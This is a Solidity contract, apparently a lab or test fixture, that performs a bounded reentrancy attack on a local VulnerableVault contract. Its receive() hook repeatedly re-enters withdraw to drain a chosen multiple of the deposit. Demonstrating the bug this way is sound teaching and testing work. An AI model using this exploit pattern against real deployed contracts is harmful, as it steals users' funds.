// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {VulnerableVault} from "../VulnerableVault.sol";

/// Re-enters a fixed number of times, so the net outflow is (rounds - 1) * deposit.
contract BoundedReentrancyAttacker {
    VulnerableVault public immutable vault;
    uint256 private unit;
    uint256 private remaining;

    constructor(VulnerableVault vault_) {
        vault = vault_;
    }

    function attack(uint256 rounds) external payable {
        unit = msg.value;
        remaining = rounds;
        vault.deposit{value: msg.value}();
        vault.withdraw(unit);
    }

    receive() external payable {
        if (remaining > 1) {
            remaining -= 1;
            vault.withdraw(unit);
        }
    }
}